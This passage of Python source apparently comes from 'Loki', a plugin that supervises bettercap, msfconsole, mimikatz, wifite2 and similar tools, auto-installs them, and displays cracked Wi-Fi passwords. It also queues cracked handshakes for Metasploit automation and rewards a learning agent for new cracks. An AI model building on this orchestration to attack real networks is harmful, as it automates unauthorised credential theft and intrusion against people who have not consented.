            cmd = spec.build(cfg, env) if spec.build is not None else None
        except Exception as exc:
            st["status"] = "error"
            st["last_error"] = f"{type(exc).__name__}: {exc}"
            return False
        if not cmd:
            st["status"] = "waiting"
            st["last_result"] = spec.waiting_hint or f"waiting for capture input ({spec.name})"
            st["command"] = []
            return False

        log_path = self.run_dir / "logs" / f"{spec.name}.log"
        log_handle = None
        try:
            log_path.parent.mkdir(parents=True, exist_ok=True)
            self.paths["handshakes"].mkdir(parents=True, exist_ok=True)
            log_handle = open(log_path, "ab", buffering=0)
            command = spawn_command(cmd)
            popen_kwargs: dict[str, Any] = {
                "stdin": subprocess.DEVNULL,
                "stdout": log_handle,
                "stderr": subprocess.STDOUT,
                "cwd": str(self.run_dir),
            }
            env = spawn_env(command)
            if env is not None:
                # omnibus msfconsole launched as ruby.exe directly: replicate
                # the .bat wrapper's cleared GEM_*/RUBY_* and embedded bin PATH.
                popen_kwargs["env"] = env
            if spec.name == "bettercap":
                # Let -caplet NAME / caplets.show find the bundled caplets/
                # folder regardless of the process working directory.
                popen_kwargs["env"] = bettercap_env(cfg, popen_kwargs.get("env"))
            proc = self._proc_factory(command, **popen_kwargs)
        except Exception as exc:
            if log_handle is not None:
                try:
                    log_handle.close()
                except Exception:
                    pass
            st["status"] = "error"
            st["last_error"] = f"{type(exc).__name__}: {exc}"
            return False
        self._procs[spec.name] = proc
        self._logs[spec.name] = log_handle
        st["status"] = "running"
        st["pid"] = getattr(proc, "pid", None)
        st["runs"] = int(st["runs"]) + 1
        st["last_run"] = now
        st["last_error"] = None
        st["last_result"] = f"running {Path(binary).name or binary} on {self.iface}"
        st["command"] = [str(part) for part in cmd]
        return True

    def _reap(self, spec: EngineSpec, cfg: dict, st: dict, rc: Any, now: float) -> None:
        self._close_log(spec.name)
        self._procs.pop(spec.name, None)
        st["pid"] = None
        st["last_exit"] = rc
        if spec.mode == "daemon":
            clean_exit = rc in (0, None)
            # A clean exit only counts as a planned recycle when the process
            # actually stayed up (msfconsole ran out its bounded keepalive
            # sleep).  An instant rc=0 - an eval ending in `exit`, a broken
            # install - counts against the crash budget instead, so the
            # supervisor backs off rather than relaunching in a hot loop.
            try:
                min_uptime = float(cfg.get("clean_exit_min_uptime",
                                           self.config.get("clean_exit_min_uptime", 5.0)))
            except (TypeError, ValueError):
                min_uptime = 5.0
            last_run = st.get("last_run")
            uptime = (now - float(last_run)) if last_run is not None else None
            planned = bool(clean_exit and (uptime is None or uptime >= max(0.0, min_uptime)))
            if not clean_exit:
                st["last_error"] = f"exit code {rc}"
            elif not planned:
                st["last_error"] = f"quick exit ({uptime:.1f}s uptime, rc 0)"
            allow_restart = bool(cfg.get("restart", self.config.get("restart", True)))
            max_restarts = int(cfg.get("max_restarts", self.config.get("max_restarts", 5)))
            backoff = float(cfg.get("restart_backoff", self.config.get("restart_backoff", 5)))
            if allow_restart and self._auto_start(spec, cfg) and (
                planned or st["restarts"] < max_restarts
            ):
                if planned:
                    # Planned recycle (e.g. msfconsole's bounded keepalive sleep
                    # ran out): relaunch without spending the crash-restart budget.
                    st["restarts"] = 0
                    delay = backoff
                else:
                    delay = backoff * (st["restarts"] + 1)
                    st["restarts"] = int(st["restarts"]) + 1
                st["status"] = "restarting"
                st["next_run"] = now + delay
            elif spec.standin is not None and self._auto_start(spec, cfg):
                error = st.get("last_error")
                self._activate_standin(spec, cfg, st, now)
                if error:
                    st["last_result"] = f"{st.get('last_result', '')} (after native {error})"
            else:
                st["status"] = "failed" if rc not in (0, None) else "exited"
                st["next_run"] = None
            return
        # periodic job finished
        st["status"] = "idle"
        if rc not in (0, None):
            st["last_error"] = f"exit code {rc}"
        if spec.after is not None:
            env = self._env(spec, cfg, st.get("binary") or "")
            env["rc"] = rc
            env["log_path"] = str(self.run_dir / "logs" / f"{spec.name}.log")
            try:
                note = spec.after(cfg, env) or {}
            except Exception as exc:
                logger.exception("Post-run step %s failed", spec.name)
                note = {"detail": f"post-run step failed: {type(exc).__name__}: {exc}"}
            detail = str(note.get("detail") or "") if isinstance(note, dict) else ""
            if detail:
                st["last_result"] = detail
        interval = float(cfg.get("interval", spec.interval or 60))
        st["next_run"] = now + interval if interval > 0 else None
        if (
            spec.boot_due
            and spec.name in self._boot_drain
            and rc in (0, None)
            and st["next_run"] is not None
        ):
            # Boot drain: a clean run stays due at once until an attempt finds
            # no input, so every queued loot item is parsed on the way up.  A
            # failed run keeps its loot and waits out the normal retry cadence
            # instead of relaunching in a loop.
            st["next_run"] = now

    def _activate_standin(self, spec: EngineSpec, cfg: dict, st: dict, now: float) -> None:
        env = self._env(spec, cfg, st.get("binary") or "")
        try:
            result = spec.standin(cfg, env) if spec.standin is not None else None
            detail = str((result or {}).get("detail") or "")
        except Exception as exc:
            logger.exception("Stand-in %s failed", spec.name)
            detail = f"fallback failed: {type(exc).__name__}: {exc}"
            st["last_error"] = detail
        st["status"] = "degraded"
        st["standin"] = True
        st["standin_label"] = f"STAND-IN ({spec.name} native not running)"
        st["last_result"] = detail or f"Python stand-in active for {spec.name}"
        attempt = int(st.get("retry_count", 0) or 0)
        st["retry_count"] = attempt + 1
        st["next_run"] = now + self._standin_backoff(spec, cfg, attempt)

    def _stop_standin(self, name: str) -> None:
        obj = self._standin_objects.pop(name, None)
        if obj is None:
            return
        stop = getattr(obj, "stop", None)
        if callable(stop):
            try:
                stop()
            except Exception:
                logger.debug("Stopping stand-in %s failed", name, exc_info=True)

    def _run_helper(self, spec: EngineSpec, cfg: dict, now: float) -> None:
        st = self._status[spec.name]
        st["runs"] = int(st["runs"]) + 1
        st["last_run"] = now
        env = self._env(spec, cfg, "")
        try:
            result = spec.handler(cfg, env) if spec.handler is not None else {}
            result = result or {}
            status = str(result.get("status", "ok"))
            detail = str(result.get("detail", ""))
            if status == "unconfigured":
                status = "ok"
            if status == "missing":
                status = "degraded"
            st["status"] = status if status in ("ok", "running", "degraded", "idle", "error", "hardware") else "ok"
            st["last_result"] = detail
            st["last_error"] = detail if status == "error" else None
        except Exception as exc:
            st["status"] = "error"
            st["last_error"] = f"{type(exc).__name__}: {exc}"
            st["last_result"] = f"helper failed: {type(exc).__name__}: {exc}"
        interval = float(cfg.get("interval", spec.interval or 60))
        st["next_run"] = now + interval if interval > 0 else None

    def _close_log(self, name: str) -> None:
        handle = self._logs.pop(name, None)
        if handle is not None:
            try:
                handle.close()
            except Exception:
                pass

    # self-heal: re-check PATH and run the installer / pip fallback once

    def _maybe_self_heal(self, missing_names: list[str]) -> None:
        if not missing_names or self._heal_thread is not None:
            return
        if not self.config.get("auto_install", False):
            return
        if self._heal_runner is None and not sys.platform.startswith("linux"):
            return
        self._heal_report = {"ran": False, "detail": "installing in background", "fixed": []}
        self._heal_thread = threading.Thread(
            target=self._self_heal_worker, args=(list(missing_names),),
            name="loki-capture-heal", daemon=True,
        )
        self._heal_thread.start()

    def _self_heal_worker(self, missing_names: list[str]) -> None:
        report: dict = {"ran": False, "detail": "", "fixed": [], "at": time.time()}
        try:
            if self._heal_runner is not None:
                result = self._heal_runner(missing_names)
                report["ran"] = True
                report["detail"] = _shorten(result or "heal runner finished", 200)
            else:
                report.update(self._default_heal(missing_names))
            fixed = []
            for name in missing_names:
                spec = self._specs_by_name.get(name)
                if spec is not None and self._resolve_binary(spec, self._engine_cfg(name)):
                    fixed.append(name)
            report["fixed"] = fixed
        except Exception as exc:
            report["detail"] = f"self-heal failed: {type(exc).__name__}: {exc}"
        self._heal_report = report

    def _default_heal(self, missing_names: list[str]) -> dict:
        details: list[str] = []
        ran = False
        pip_fallbacks = {"wifite2": ["wifite"]}
        for name in missing_names:
            for package in pip_fallbacks.get(name, ()):
                pip = [sys.executable, "-m", "pip", "install", "--user", "--quiet", package]
                for extra in (["--break-system-packages"], []):
                    try:
                        proc = subprocess.run(pip[:5] + extra + pip[5:], capture_output=True,
                                              text=True, timeout=120)
                        ran = True
                        details.append(f"pip --user {package}: exit {proc.returncode}")
                        if proc.returncode == 0:
                            break
                    except Exception as exc:
                        details.append(f"pip {package} failed: {exc}")
        script = Path(__file__).resolve().parent.parent / "tools" / "install_capture_engines.sh"
        if script.exists():
            env = dict(os.environ)
            env.setdefault("LOKI_AUTO_INSTALL", "1")
            try:
                proc = subprocess.run(
                    ["bash", str(script), "--auto"], capture_output=True, text=True,
                    timeout=float(self.config.get("install_timeout", 900)), env=env,
                )
                ran = True
                tail = [line for line in (proc.stdout or "").strip().splitlines() if line.strip()]
                details.append(f"installer exit {proc.returncode}" + (f": {tail[-1][:100]}" if tail else ""))
            except Exception as exc:
                details.append(f"installer failed: {type(exc).__name__}: {exc}")
        else:
            details.append("installer script not found")
        return {"ran": ran, "detail": "; ".join(details) or "nothing to install", "at": time.time()}

    def wait_for_heal(self, timeout: float = 5.0) -> bool:
        thread = self._heal_thread
        if thread is None:
            return True
        thread.join(timeout=timeout)
        return not thread.is_alive()

    # reporting

    def cracks(self, limit: int = 20) -> list[dict]:
        return parse_potfiles(self.paths, limit=limit)

    def _engine_view(self, spec: EngineSpec, st: dict, cfg: dict) -> dict:
        view = dict(st)
        status = str(st.get("status", "pending"))
        kind = spec.kind
        detail = str(st.get("last_result") or st.get("last_error") or "").strip()
        view["kind"] = kind
        view["state"] = STATE_LABELS.get(status, "RUN")
        view["state_short"] = view["state"]
        standin = bool(st.get("standin"))
        view["standin"] = standin
        # True only when a real native binary is behind the row (never a stand-in).
        view["live"] = status == "running" and not standin
        view["standin_label"] = str(
            st.get("standin_label") or ("STAND-IN — Python fallback, not the real binary" if standin else "")
        )
        fix_cmd = spec.fix_cmd
        if status == "running":
            reason = detail or f"running {Path(str(st.get('binary') or spec.name)).name} on {self.iface}"
            fix = "none — running"
        elif status == "ok":
            reason = detail or f"{spec.name} active"
            if kind == "cloud-optional":
                fix = f"optional upgrade: {detail.split('optional upgrade:', 1)[-1].strip()}" if "optional" in detail else "optional: add an API key to upload to the cloud; local queue already works"
            else:
                fix = "none — running"
        elif status == "degraded":
            reason = detail or f"Python stand-in active for {spec.name}"
            if not reason.upper().startswith("STAND-IN"):
                if reason.startswith("Python") or "fallback" in reason or "after native" in reason:
                    reason = f"STAND-IN — {reason}"
                else:
                    reason = f"STAND-IN — Python stand-in: {reason}"
            fix = f"install the native binary: {fix_cmd}" if fix_cmd else "none — Python stand-in running"
            if st.get("iface_missing"):
                missing = st["iface_missing"]
                reason = f"iface {missing} not present — attach the adapter or set [plugins.capture_engines] iface; {reason}"
                fix = f"attach the monitor-mode adapter for {missing} or set [plugins.capture_engines] iface to an existing interface"
                fix_cmd = "ls /sys/class/net"
        elif status == "restarting":
            attempt = int(st.get("restarts", 0) or 0)
            limit = int(cfg.get("max_restarts", self.config.get("max_restarts", 5)) or 5)
            if st.get("last_error"):
                err = str(st.get("last_error")).strip()
                reason = f"restarting after {err} (attempt {attempt}/{limit}); falls back to the Python stand-in after the last try"
            else:
                reason = "recycling after clean exit (bounded keepalive sleep); relaunching automatically"
            fix = "auto-restart in progress — nothing to do unless it keeps failing"
        elif status == "hardware":
            port = str(cfg.get("port") or "/dev/ttyUSB0")
            reason = detail or f"ESP32 Marauder devboard not attached at {port} (hardware-only engine)"
            fix = "attach or flash the ESP32 Marauder devboard on USB — it starts automatically"
            fix_cmd = f"ls -l {port}"
        elif status == "disabled":
            reason = "disabled in config"
            fix = f"set enabled = true under [plugins.capture_engines.engines.{spec.name}]"
        elif status == "stopped":
            reason = "stopped"
            fix = "restart Loki to start it again"
        elif status in ("error", "failed"):
            reason = str(st.get("last_error") or f"{spec.name} failed")
            fix = f"check {spec.name}.log and reinstall: {fix_cmd}" if fix_cmd else "check the Loki log"
        elif status in ("waiting", "idle"):
            reason = detail or "installed; waiting for captures"
            fix = "none — waiting for input"
        else:
            reason = detail or status
            fix = "none — running"
        view["reason"] = _shorten(reason)
        view["detail"] = view["reason"]
        view["fix"] = _shorten(fix) or "none — running"
        view["fix_command"] = fix_cmd
        view["tag"] = view["state"]
        view["bucket"] = view["state"]
        return view

    # structured crack/handshake events for the msf automation consumer

    def _metasploit_signature(self) -> tuple:
        items = []
        watched = (
            list(_capture_files(self.paths))
            + list(_potfile_paths(self.paths))
            + [Path(self.paths["pmkid"])]
        )
        for path in watched:
            try:
                stat = path.stat()
            except OSError:
                continue
            items.append((str(path), stat.st_mtime_ns, stat.st_size))
        return tuple(sorted(items))

    def _refresh_metasploit_queue(self) -> list[dict]:
        """Merge newly recorded cracks/handshakes into the msf event queue.

        Re-scans only when a capture/potfile stat changed, so a tick is one
        glob+stat; events are deduplicated by id (crack key / pcap file name)
        so a repeated scan or a supervisor restart never doubles an event.
        The same list is published in the snapshot and written to
        handshakes/metasploit_queue.json for a separate consumer module.
        """
        queue_path = Path(self.paths["handshakes"]) / METASPLOIT_QUEUE_FILE
        signature = self._metasploit_signature()
        if signature == self._msf_signature and (not self._msf_events or queue_path.exists()):
            return [dict(event) for event in self._msf_events[-METASPLOIT_QUEUE_LIMIT:]]
        self._msf_signature = signature
        try:
            fresh = collect_metasploit_events(self.paths)
        except Exception:
            logger.debug("metasploit queue scan failed", exc_info=True)
            fresh = []
        added = False
        for event in fresh:
            event_id = str(event.get("id") or "")
            if not event_id or event_id in self._msf_event_ids:
                continue
            self._msf_event_ids.add(event_id)
            self._msf_events.append(event)
            added = True
        hash_path = str(self.paths["pmkid"]) if Path(self.paths["pmkid"]).exists() else ""
        if hash_path:
            for event in self._msf_events:
                if not event.get("hccapx"):
                    event["hccapx"] = hash_path
        if len(self._msf_events) > METASPLOIT_QUEUE_LIMIT:
            self._msf_events = self._msf_events[-METASPLOIT_QUEUE_LIMIT:]
        if added or not queue_path.exists():
            self._write_metasploit_queue(queue_path)
        return [dict(event) for event in self._msf_events]

    def _write_metasploit_queue(self, queue_path: Path) -> None:
        try:
            queue_path.parent.mkdir(parents=True, exist_ok=True)
            payload = {
                "updated": time.time(),
                "count": len(self._msf_events),
                "events": self._msf_events,
            }
            queue_path.write_text(json.dumps(payload, indent=2), encoding="utf-8")
        except OSError:
            logger.debug("Could not write metasploit queue %s", queue_path, exc_info=True)

    @property
    def state(self) -> dict:
        with self._lock:
            queue = self._refresh_metasploit_queue()
            engines = {}
            for name, st in self._status.items():
                spec = self._specs_by_name.get(name)
                cfg = self._engine_cfg(name)
                engines[name] = self._engine_view(spec, st, cfg) if spec is not None else dict(st)
            summary = {"total": len(engines)}
            summary["running"] = sum(
                1 for e in engines.values()
                if e["status"] in ("running", "ok", "idle", "waiting")
            )
            summary["ok"] = sum(1 for e in engines.values() if e["status"] == "ok")
            summary["degraded"] = sum(1 for e in engines.values() if e["status"] == "degraded")
            summary["hardware"] = sum(1 for e in engines.values() if e["status"] == "hardware")
            summary["optional"] = sum(
                1 for e in engines.values() if e.get("kind") == "cloud-optional"
            )
            for key in SUMMARY_STATUS_KEYS:
                summary[key] = sum(1 for e in engines.values() if e["status"] == key)
            # Missing and unconfigured are eliminated from the payload by design.
            summary["missing"] = 0
            summary["unconfigured"] = 0
            summary["active"] = summary["total"] - summary["disabled"]
            cracks = self.cracks(limit=8)
            # Same crack list under summary.cracks: the A2C brain keys on
            # crack["key"] ("ssid|passwd") to pay out only for new cracks.
            summary["cracks"] = cracks
            summary["crack_count"] = len(cracks)
            heal_pending = bool(self._heal_thread is not None and self._heal_thread.is_alive())
            mim_cfg = self._engine_cfg("mimikatz")
            clone_info = self._mimikatz_clone() if "mimikatz" in engines else {"found": False}
            mim_view = engines.get("mimikatz")
            if isinstance(mim_view, dict):
                binary = str(mim_view.get("binary") or "")
                explicit = str(mim_cfg.get("bin") or "").strip()
                if binary and clone_info.get("found") and _same_path(binary, clone_info.get("exe")):
                    mim_view["binary_source"] = "clone"
                elif binary and explicit and _same_path(binary, explicit):
                    mim_view["binary_source"] = "config"
                elif binary:
                    mim_view["binary_source"] = "path"
                else:
                    mim_view["binary_source"] = "standin"
                if clone_info.get("found"):
                    mim_view["clone"] = clone_info
            h4x_cfg = self._engine_cfg("h4x_tools")
            h4x_info = self._h4x_tools_clone() if "h4x_tools" in engines else {"found": False}
            h4x_view = engines.get("h4x_tools")
            if isinstance(h4x_view, dict):
                binary = str(h4x_view.get("binary") or "")
                explicit = str(h4x_cfg.get("bin") or "").strip()
                if binary and h4x_info.get("found") and _same_path(binary, h4x_info.get("entry")):
                    h4x_view["binary_source"] = "clone"
                elif binary and explicit and _same_path(binary, explicit):
                    h4x_view["binary_source"] = "config"
                elif binary:
                    h4x_view["binary_source"] = "path"
                else:
                    h4x_view["binary_source"] = "standin"
                if h4x_info.get("found"):
                    h4x_view["clone"] = h4x_info
            return {
                "summary": summary,
                "engines": engines,
                "run_dir": str(self.run_dir),
                "iface": self.iface,
                "cracks": cracks,
                "metasploit_queue": queue,
                "metasploit_queue_file": str(self.paths["handshakes"] / METASPLOIT_QUEUE_FILE),
                "mimikatz_clone": clone_info,
                "h4x_tools_clone": h4x_info,
                "self_heal": dict(self._heal_report),
                "self_heal_pending": heal_pending,
            }

    def status_line(self) -> str:
        snapshot = self.state
        summary = snapshot["summary"]
        parts = [f"CAP {summary['running']} run/{summary['total']}"]
        if summary["degraded"]:
            parts.append(f"{summary['degraded']} degr")
        if summary["hardware"]:
            parts.append(f"{summary['hardware']} hw")
        errors = summary["error"] + summary["failed"]
        if errors:
            parts.append(f"{errors} err")
        cracks = snapshot["cracks"]
        if cracks:
            parts.append(f"crack {cracks[0].get('ssid', '?')}")
        return " | ".join(parts)

    def render(self, width: int, height: int) -> Any:
        """Compose a capture-engine status panel (Pillow Image or None)."""
        try:
            from PIL import Image, ImageDraw, ImageFont
        except Exception:
            return None
        image = Image.new("RGB", (width, height), (8, 12, 22))
        draw = ImageDraw.Draw(image)
        try:
            font = ImageFont.truetype("DejaVuSans.ttf", 12)
        except Exception:
            try:
                font = ImageFont.load_default(size=12)
            except Exception:
                font = ImageFont.load_default()
        snapshot = self.state
        summary = snapshot["summary"]
        draw.text(
            (10, 8),
            f"CAPTURE ENGINES  RUN {summary['running']}/{summary['total']}  DEGR {summary['degraded']}  HW {summary['hardware']}",
            font=font,
            fill=(120, 255, 170),
        )
        colors = {
            "RUN": (80, 240, 120), "DEGR": (240, 200, 70), "HW": (140, 160, 255),
            "OFF": (110, 110, 120),
        }
        row_h = 17
        y = 28
        max_rows = max(1, (height - y - 34) // row_h)
        items = list(snapshot["engines"].items())
        shown = items[:max_rows]
        for name, engine in shown:
            color = colors.get(engine.get("state", "RUN"), (200, 200, 200))
            draw.ellipse((12, y + 4, 20, y + 12), fill=color)
            label = f"{name:<14} {engine.get('state', 'RUN'):<4} {engine.get('reason', '')}"
            draw.text((28, y), label[:64], font=font, fill=(220, 230, 240))
            y += row_h
        if len(items) > len(shown):
            draw.text((28, y), f"+{len(items) - len(shown)} more", font=font, fill=(160, 170, 190))
            y += row_h
        cracks = snapshot["cracks"]
        if cracks:
            crack = cracks[0]
            draw.text(
                (10, height - 42),
                f"CRACK {crack.get('ssid', '?')}: {crack.get('passwd', '?')}"[:74],
                font=font,
                fill=(255, 210, 90),
            )
        return image


# Unified tools list for the stats/tools pages (web + TFT)

def _plugin_row(name: str, status: str, state: str, reason: str,
                fix: str = "none — running", fix_command: str = "",
                category: str = "plugin") -> dict:
    return {
        "id": f"plugin:{name}",
        "name": name,
        "kind": "plugin",
        "category": category,
        "mode": "plugin",
        "status": status,
        "state": state,
        "state_short": state,
        "reason": _shorten(reason),
        "fix": _shorten(fix) or "none — running",
        "fix_command": str(fix_command or ""),
        "detail": _shorten(reason),
        "install": "",
    }


def plugin_tool_rows(shared_state: dict | None) -> list[dict]:
    """One row per loaded plugin, derived from shared_state (no recompute needed)."""
    shared = shared_state if isinstance(shared_state, dict) else {}
    listed: list[str] = []
    entries = shared.get("plugins")
    if isinstance(entries, list):
        for entry in entries:
            if isinstance(entry, dict) and entry.get("name"):
                listed.append(str(entry["name"]))
            elif isinstance(entry, str):
                listed.append(entry)
    if not listed:
        for key, pname in (
            ("a2c_brain", "a2c_brain"), ("capture_engines", "capture_engines"),
            ("display-password", "display-password"), ("krawl_honeypot", "krawl_honeypot"),
            ("loki_animation", "loki_animation"), ("themes", "themes"),
        ):
            if key in shared:
                listed.append(pname)
    capture = shared.get("capture_engines")
    if not isinstance(capture, dict):
        capture = {}
    rows: list[dict] = []
    for name in listed:
        if name == "a2c_brain":
            brain = shared.get("a2c_brain")
            if isinstance(brain, dict):
                action = brain.get("current_action", "idle")
                try:
                    conf = float(brain.get("confidence", 0) or 0)
                    steps = int(brain.get("steps", 0) or 0)
                except (TypeError, ValueError):
                    conf, steps = 0.0, 0
                source = str(brain.get("source", "none"))
                learning = bool(brain.get("learning", True))
                if source in ("", "none") and steps == 0:
                    rows.append(_plugin_row(
                        name, "degraded", "DEGR",
                        "A2C brain loaded but has no telemetry yet",
                        "enable capture_engines or bettercap so the brain has observations",
                    ))
                else:
                    rows.append(_plugin_row(
                        name, "running", "RUN",
                        f"A2C action {action} ({conf:.0%}), {steps} steps, telemetry source {source}",
                        "none — learning" if learning else "optional: set learning = true in [plugins.a2c_brain]",
                    ))
            else:
                rows.append(_plugin_row(
                    name, "degraded", "DEGR",
                    "A2C brain plugin is loaded but has not published state yet",
                    "check [plugins.a2c_brain] enabled = true and restart Loki",
                ))
        elif name == "capture_engines":
            summary = capture.get("summary") if isinstance(capture, dict) else {}
            if not isinstance(summary, dict):
                summary = {}
            reason = (
                f"capture engines: {summary.get('running', 0)} RUN, "
                f"{summary.get('degraded', 0)} DEGR, {summary.get('hardware', 0)} HW, "
                f"{summary.get('optional', 0)} optional"
            )
            fix = "none — every engine is running or has a live fallback"
            fix_cmd = ""
            if summary.get("degraded"):
                fix = "install native binaries: " + INSTALL_SCRIPT_FIX
                fix_cmd = INSTALL_SCRIPT_FIX
            elif summary.get("hardware"):
                fix = "attach the ESP32 Marauder devboard on USB (optional hardware)"
                fix_cmd = "ls -l /dev/ttyUSB0"
            rows.append(_plugin_row(name, "running", "RUN", reason, fix, fix_cmd))
        elif name == "display-password":
            cracks = capture.get("cracks") if isinstance(capture, dict) else []
            count = len(cracks) if isinstance(cracks, list) else 0
            rows.append(_plugin_row(
                name, "ok", "RUN",
                f"cracked-AP card renderer ready — {count} cracked network(s) in potfiles",
                "none — running",
            ))
        elif name == "krawl_honeypot":
            krawl = shared.get("krawl") if isinstance(shared.get("krawl"), dict) else shared.get("krawl_honeypot")
            if isinstance(krawl, dict):
                if krawl.get("online"):
                    rows.append(_plugin_row(
                        name, "running", "RUN",
                        f"Krawl online — {krawl.get('total_attacks', 0)} attacks, "
                        f"{krawl.get('credentials_captured', 0)} credentials captured",
                        "none — running",
                    ))
                else:
                    err = str(krawl.get("last_error") or "no response")[:60]
                    rows.append(_plugin_row(
                        name, "degraded", "DEGR",
                        f"Krawl API offline at 127.0.0.1:5000 ({err})",
                        "start Krawl (default http://127.0.0.1:5000) or set [main.plugins.krawl_honeypot] url",
                        "curl -sS http://127.0.0.1:5000/loki-krawl/metrics | head",
                    ))
            else:
                rows.append(_plugin_row(
                    name, "degraded", "DEGR",
                    "krawl_honeypot has not published state yet",
                    "check [main.plugins.krawl_honeypot] enabled = true and restart Loki",
                ))
        elif name == "loki_animation":
            dragon = shared.get("loki_animation")
            if not isinstance(dragon, dict):
                dragon = shared.get("dragon")
            if isinstance(dragon, dict) and dragon.get("stage"):
                rows.append(_plugin_row(
                    name, "running", "RUN",
                    f"dragon {dragon.get('stage')} lvl {dragon.get('level', 0)} — mood {dragon.get('mood', '?')}",
                    "none — running",
                ))
            else:
                rows.append(_plugin_row(
                    name, "degraded", "DEGR",
                    "dragon animation has no state yet",
                    "check [plugins.loki_animation] enabled = true",
                ))
        elif name == "themes":
            themes = shared.get("themes")
            if isinstance(themes, dict) and themes.get("active"):
                rows.append(_plugin_row(
                    name, "running", "RUN",
                    f"theme {themes.get('active')} — {len(themes.get('available') or [])} backdrops available",
                    "none — running",
                ))
            else:
                rows.append(_plugin_row(
                    name, "degraded", "DEGR",
                    "theme plugin has no active theme yet",
                    "check [plugins.themes] enabled = true",
                ))
        elif name == "h4x_tools":
            h4x = shared.get("h4x_tools")
            if isinstance(h4x, dict) and h4x:
                version = str(h4x.get("version") or "")
                tools_n = h4x.get("tools", 0)
                detail = str(h4x.get("last_result") or "").strip() or "ready"
                reason = f"H4X-Tools {version} — {tools_n} tools · {detail}"
                if h4x.get("enabled") is False:
                    rows.append(_plugin_row(name, "disabled", "OFF", "disabled in config",
                                            "set enabled = true under [plugins.h4x_tools]"))
                elif h4x.get("available") and h4x.get("deps") is False:
                    rows.append(_plugin_row(name, "degraded", "DEGR", reason + " · deps missing",
                                            "install requirements: bash tools/install_capture_engines.sh",
                                            "bash tools/install_capture_engines.sh"))
                elif h4x.get("available"):
                    rows.append(_plugin_row(name, "running", "RUN", reason, "none — running"))
                elif h4x.get("found"):
                    rows.append(_plugin_row(name, "degraded", "DEGR",
                                            f"H4X-Tools clone at {h4x.get('path')} is not launchable",
                                            "install python3 + venv: bash tools/install_capture_engines.sh",
                                            "bash tools/install_capture_engines.sh"))
                else:
                    rows.append(_plugin_row(name, "degraded", "DEGR",
                                            "H4X-Tools stand-in — no clone found",
                                            f"git clone {H4X_TOOLS_REPO} /opt/loki/h4x-tools",
                                            f"git clone {H4X_TOOLS_REPO} /opt/loki/h4x-tools"))
            else:
                rows.append(_plugin_row(name, "degraded", "DEGR",
                                        "h4x_tools plugin loaded but has not published state yet",
                                        "check [plugins.h4x_tools] enabled = true and restart Loki"))
        else:
            rows.append(_plugin_row(name, "ok", "RUN", f"{name} plugin loaded", "none — running"))
    return rows


def build_tools_snapshot(shared_state: dict | None = None, capture_state: dict | None = None) -> dict:
    """Unified tools view: 16 engines + every plugin, each with state/reason/fix."""
    shared = shared_state if isinstance(shared_state, dict) else {}
    capture = capture_state if isinstance(capture_state, dict) else shared.get("capture_engines")
    if not isinstance(capture, dict):
        capture = {}
    items: list[dict] = []
    engines = capture.get("engines")
    if isinstance(engines, dict):
        for name, engine in engines.items():
            if not isinstance(engine, dict):
                continue
            items.append({
                "id": f"engine:{name}",
                "name": name,
                "kind": "engine",
                "category": engine.get("kind", "native"),
                "mode": engine.get("mode", ""),
                "status": engine.get("status", "degraded"),
                "state": engine.get("state", "RUN"),
                "state_short": engine.get("state", "RUN"),
                "reason": _shorten(engine.get("reason", "")),
                "fix": _shorten(engine.get("fix", "")) or "none — running",
                "fix_command": str(engine.get("fix_command", "")),
                "detail": _shorten(engine.get("last_result") or engine.get("last_error") or ""),
                "install": engine.get("install", ""),
            })
            if isinstance(engine.get("clone"), dict):
                items[-1]["clone"] = dict(engine["clone"])
    clone = capture.get("mimikatz_clone")
    if not (isinstance(clone, dict) and clone.get("found")) and isinstance(engines, dict):
        mim_engine = engines.get("mimikatz")
        if isinstance(mim_engine, dict) and isinstance(mim_engine.get("clone"), dict):
            clone = mim_engine.get("clone")
    if isinstance(clone, dict) and clone.get("found"):
        launchable = bool(clone.get("launchable"))
        clone_line = mimikatz_clone_line(clone)
        items.append({
            "id": "mimikatz:clone",
            "name": "mimikatz clone",
            "kind": "engine",
            "category": "native",
            "mode": "periodic",
            "status": "ok" if launchable else "degraded",
            "state": "RUN" if launchable else "FB",
            "state_short": "RUN" if launchable else "FB",
            "reason": _shorten(clone_line),
            "fix": _shorten(mimikatz_clone_fix(clone)),
            "fix_command": "" if launchable else _shorten(mimikatz_clone_fix(clone)),
            "detail": _shorten(clone_line),
            "install": "",
            "clone": dict(clone),
        })
    h4x_clone = capture.get("h4x_tools_clone")
    if not (isinstance(h4x_clone, dict) and h4x_clone.get("found")) and isinstance(engines, dict):
        h4x_engine = engines.get("h4x_tools")
        if isinstance(h4x_engine, dict) and isinstance(h4x_engine.get("clone"), dict):
            h4x_clone = h4x_engine.get("clone")
    if isinstance(h4x_clone, dict) and h4x_clone.get("found"):
        launchable = bool(h4x_clone.get("launchable"))
        h4x_line = h4x_tools_clone_line(h4x_clone)
        items.append({
            "id": "h4x_tools:clone",
            "name": "h4x-tools clone",
            "kind": "engine",
            "category": "native",
            "mode": "periodic",
            "status": "ok" if launchable else "degraded",
            "state": "RUN" if launchable else "FB",
            "state_short": "RUN" if launchable else "FB",
            "reason": _shorten(h4x_line),
            "fix": _shorten(h4x_tools_clone_fix(h4x_clone)),
            "fix_command": "" if launchable else _shorten(h4x_tools_clone_fix(h4x_clone)),
            "detail": _shorten(h4x_line),
            "install": "",
            "clone": dict(h4x_clone),
        })
    plugin_rows = plugin_tool_rows(shared)
    items.extend(plugin_rows)
    by_name = {row["name"]: row for row in plugin_rows}
    entries = shared.get("plugins")
    if isinstance(entries, list):
        for entry in entries:
            if isinstance(entry, dict) and entry.get("name") in by_name:
                row = by_name[entry["name"]]
                entry["state"] = row["state"]
                entry["reason"] = row["reason"]
                entry["fix"] = row["fix"]
                entry["fix_command"] = row["fix_command"]
                entry["category"] = row["category"]
    summary = {"total": len(items), "running": 0, "degraded": 0, "hardware": 0,
               "optional": 0, "ok": 0, "error": 0, "disabled": 0, "missing": 0, "unconfigured": 0}
    for item in items:
        status = item.get("status")
        if status in ("running", "ok", "idle", "waiting"):
            summary["running"] += 1
        if status == "ok":
            summary["ok"] += 1
        if status == "degraded":
            summary["degraded"] += 1
        if status == "hardware":
            summary["hardware"] += 1
        if item.get("category") == "cloud-optional":
            summary["optional"] += 1
        if status == "error":
            summary["error"] += 1
        if status == "disabled":
            summary["disabled"] += 1
    summary["missing"] = 0
    summary["unconfigured"] = 0
    return {"updated": time.time(), "summary": summary, "items": items}


# Loki plugin wrapper

class CaptureEnginesPlugin(Plugin):
    """Plugin entry point: starts the supervisor on boot and on every tick."""

    def __init__(self, config=None):
        super().__init__(config)
        self.supervisor: CaptureEngineSupervisor | None = None
